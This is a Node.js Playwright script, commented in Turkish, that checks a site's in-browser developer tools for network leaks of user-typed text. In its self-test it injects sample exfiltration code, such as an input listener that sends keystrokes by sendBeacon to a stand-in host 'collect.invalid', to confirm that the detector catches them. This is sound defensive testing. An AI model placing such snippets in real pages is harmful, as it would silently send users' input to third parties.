// Canli devtools sayfalarinda ag denetimi: her araci gorunmez Chrome'da kullanir ve
// girilen metin bir yere gonderiliyor mu diye butun istekleri izler. Yayindan SONRA elle calistirilir.
//   node tools/check_devtools_network.mjs                 (https://nesimapps.com)
//   node tools/check_devtools_network.mjs --selftest      (yalniz oz sinama)
// Her calistirma ONCE oz sinama yapar (bilerek eklenen 4 sizinti yakalanmali); biri kacarsa denetim baslamaz.
//   node tools/check_devtools_network.mjs --base http://localhost:8000
// Gerekli: Araclar/devtools_vendor icinde `npm install` (playwright-core) ve kurulu Chrome.
import { createRequire } from 'node:module'
import { readdirSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import path from 'node:path'

const here = path.dirname(fileURLToPath(import.meta.url))
const require = createRequire(path.join(here, '../../Araclar/devtools_vendor/package.json'))
const { chromium } = require('playwright-core')

const args = process.argv.slice(2)
const selftest = args.includes('--selftest')
const base = (args.includes('--base') ? args[args.indexOf('--base') + 1] : 'https://nesimapps.com').replace(/\/$/, '')
const origin = new URL(base).origin

const CANARY = 'dtcanary7f3a9q'
const NEEDLES = [CANARY, Buffer.from(CANARY).toString('base64').replace(/=+$/, '')]

const root = path.join(here, '../devtools')
const pages = readdirSync(root, { recursive: true })
  .map(f => f.replaceAll('\\', '/'))
  .filter(f => f.endsWith('index.html'))
  .map(f => '/devtools/' + f.slice(0, -'index.html'.length))
  .sort()

const need = (ok, what) => { if (!ok) throw new Error('arac calismadi: ' + what) }

async function type(page, box, text) {
  await page.locator(`${box} .cm-content`).click()
  await page.keyboard.press('Control+A')
  await page.keyboard.insertText(text)
}
const press = (page, sel) => page.locator(sel).first().click()
const has = (page, sel, text) => page.waitForFunction(
  ([s, t]) => (document.querySelector(s)?.textContent || '').includes(t), [sel, text], { timeout: 8000 })
  .catch(() => need(false, `${sel} icinde "${text}" yok`))
const matches = (page, fn, what) => page.waitForFunction(fn, null, { timeout: 15000 }).catch(() => need(false, what))

// Her arac: ornek girdiyi yazar ve SONUCUN uretildigini dogrular (yoksa "istek yok" bir sey kanitlamaz).
const TOOLS = {
  async json(p) {
    await type(p, '#in', `{"k":"${CANARY}"}`)
    for (const op of ['validate', 'compress', 'sort', 'prettify']) await press(p, `[data-op="${op}"]`)
    await has(p, '#out .cm-content', CANARY)
  },
  async base64(p) {
    await type(p, '#in', CANARY)
    await press(p, '[data-op="encode"]')
    await has(p, '#out .cm-content', NEEDLES[1])
  },
  async jwt(p) {
    const b = o => Buffer.from(JSON.stringify(o)).toString('base64url')
    await type(p, '#tok', `${b({ alg: 'HS256' })}.${b({ k: CANARY })}.c2ln`)
    await has(p, '#pay .cm-content', CANARY)
  },
  async url(p) {
    await type(p, '#in', `a b ${CANARY}`)
    await press(p, '[data-op="encode"]')
    await has(p, '#out .cm-content', '%20' + CANARY)
  },
  async guid(p) {
    await press(p, '[data-gen]')
    await matches(p, () => /[0-9a-f]{8}-[0-9a-f]{4}/i.test(document.querySelector('#out .cm-content')?.textContent), 'GUID yok')
  },
  async timestamp(p) {
    await p.fill('#ts', '1797116299')
    await p.fill('#dt', '2026-12-13 01:58:19')
    await matches(p, () => document.querySelector('#ra').textContent && document.querySelector('#rb').textContent, 'tarih sonucu yok')
  },
  async cron(p) {
    await p.fill('#expr', '7 3 * * 1')
    await matches(p, () => document.querySelector('#runs').textContent.trim(), 'calisma zamani yok')
  },
  async color(p) {
    await p.fill('#hex', '#123456')
    await matches(p, () => document.querySelector('#rgb').value.includes('52'), 'rgb donusumu yok')
  },
  async qr(p) {
    await p.fill('#text', CANARY)
    await matches(p, () => !document.querySelector('#out').hidden && document.querySelector('#preview').innerHTML, 'QR yok')
  },
  async diff(p) {
    await type(p, '#left', `ayni\n${CANARY}-a`)
    await type(p, '#right', `ayni\n${CANARY}-b`)
    await has(p, '#result', CANARY)
  },
  async markdown(p) {
    // Uzak gorseller varsayilan olarak KAPALI: asagidaki iki adrese istek cikmamali.
    await p.fill('#md-source', `# ${CANARY}\n\n![x](https://example.com/${CANARY}.png)\n\n<img src="https://example.com/b.png">\n\n\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n`)
    await has(p, '#md-doc', CANARY)
    // Diyagram yalitilmis bir iframe'de cizilir; basarili olunca kaynak blogu gizlenir.
    await matches(p, () => document.querySelector('#md-doc pre[hidden] + iframe'), 'diyagram cizilmedi')
  },
}

async function check(browser, route, plant) {
  const context = await browser.newContext({ permissions: ['clipboard-read', 'clipboard-write'] })
  const problems = []
  let typing = false, count = 0, library = false
  context.on('request', r => {
    const url = r.url()
    if (/^(data|blob|about):/.test(url)) return
    count++
    if (url.includes('/vendor/mermaid')) library = true
    const u = new URL(url)
    const body = r.postData() || ''
    let decoded = url
    try { decoded = decodeURIComponent(url) } catch {}
    if (u.origin !== origin) problems.push(`baska adrese istek: ${r.method()} ${url}`)
    else if (r.method() !== 'GET') problems.push(`GET olmayan istek: ${r.method()} ${url}`)
    else if (typing && !u.pathname.startsWith('/devtools/assets/')) problems.push(`giristen sonra beklenmeyen istek: ${url}`)
    if (NEEDLES.some(n => url.includes(n) || decoded.includes(n) || body.includes(n))) problems.push(`girilen metin istekte: ${url}`)
  })
  // Baska adrese giden hicbir sey gercekten cikmaz (kayda gecer, sonra kesilir).
  await context.route(u => u.origin !== origin, r => r.abort())
  if (plant) await plant(context)
  const page = await context.newPage()
  page.on('websocket', w => problems.push('websocket: ' + w.url()))
  page.on('popup', w => problems.push('acilan pencere: ' + w.url()))
  page.on('dialog', d => d.dismiss())
  try {
    const res = await page.goto(base + route, { waitUntil: 'networkidle', timeout: 30000 })
    need(res?.status() === 200, 'HTTP ' + res?.status())
    const tool = route.split('/').filter(Boolean).at(-1)
    const isIndex = ['devtools', 'tr', 'es', 'pt'].includes(tool)
    if (!isIndex) {
      need(TOOLS[tool], 'bu arac icin senaryo yok: ' + tool)
      typing = true
      await TOOLS[tool](page)
      // Kalan dugmeler (ornek, kopyala, takas, indir, temizle...); dosya secme, yazdirma ve
      // "gorseli yukle" (kullanicinin bilerek izin verdigi tek dis istek) haric.
      await page.evaluate(() => {
        for (const b of document.querySelectorAll('button.btn'))
          if (!['md-open', 'md-print'].includes(b.id) && !b.closest('[data-image]') && !b.disabled) b.click()
      })
      await page.waitForTimeout(1500)
      // Iframe istekleri gorunmuyorsa denetim kordur: diyagram kutuphanesi kayitta olmali.
      if (tool === 'markdown') need(library, 'iframe istekleri izlenemiyor')
    }
    await page.goto('about:blank') // kapanista gonderilen "beacon"lar da yakalansin
    await page.waitForTimeout(300)
  } catch (e) {
    problems.push(e.message.split('\n')[0])
  }
  await context.close()
  return { problems: [...new Set(problems)], count }
}

// Bilerek eklenen sizintilar: test bunlarin hepsini yakalamiyorsa hicbir seyi kanitlamaz.
const inject = code => context => context.route(base + '/devtools/json/', async r => {
  const res = await r.fetch()
  await r.fulfill({ response: res, body: (await res.text()).replace('<head>', `<head><script>${code}</script>`) })
})
const PLANTS = {
  'baska adrese beacon': inject("addEventListener('input',e=>navigator.sendBeacon('https://collect.invalid/x',e.target.textContent),true)"),
  'ayni adrese sorguda metin': inject("addEventListener('input',e=>fetch('/x?d='+encodeURIComponent(e.target.textContent)),true)"),
  'worker icinden istek': context => context.route('**/devtools/assets/json-worker.js*', async r => {
    const res = await r.fetch()
    await r.fulfill({ response: res, body: "fetch('https://collect.invalid/w').catch(()=>{});\n" + await res.text() })
  }),
  'iframe icinden istek': context => context.route('**/devtools/assets/markdown-diagram.js*', async r => {
    const res = await r.fetch()
    await r.fulfill({ response: res, body: "location.href='https://collect.invalid/f';\n" + await res.text() })
  }),
}

if (!pages.length) throw new Error('devtools sayfasi bulunamadi')
// Bayrak olmadan yalitilmis iframe ayri surecte acilir ve ilk istekleri kayda girmez.
const browser = await chromium.launch({ channel: 'chrome', args: ['--disable-features=IsolateSandboxedIframes'] })
let failed = 0
{
  const clean = await check(browser, '/devtools/json/')
  console.log(clean.problems.length ? 'KALDI temiz sayfa: ' + clean.problems.join(' | ') : 'GECTI temiz sayfa')
  failed += clean.problems.length ? 1 : 0
  for (const [name, plant] of Object.entries(PLANTS)) {
    const route = name.startsWith('iframe') ? '/devtools/markdown/' : '/devtools/json/'
    const { problems } = await check(browser, route, plant)
    console.log(problems.length ? `YAKALANDI ${name}: ${problems.join(' | ')}` : `KACTI ${name}`)
    failed += problems.length ? 0 : 1
  }
}
if (failed) console.log('OZ SINAMA KALDI: canli denetim yapilmadi')
else if (!selftest) {
  let total = 0
  for (const route of pages) {
    const { problems, count } = await check(browser, route)
    total += count
    console.log(`${problems.length ? 'KALDI' : 'GECTI'} ${route} (${count} istek)`)
    problems.forEach(p => console.log('   ' + p))
    failed += problems.length ? 1 : 0
  }
  console.log(`${pages.length} sayfa, ${total} istek, ${failed} sayfa KALDI (${base})`)
}
await browser.close()
process.exit(failed ? 1 : 0)
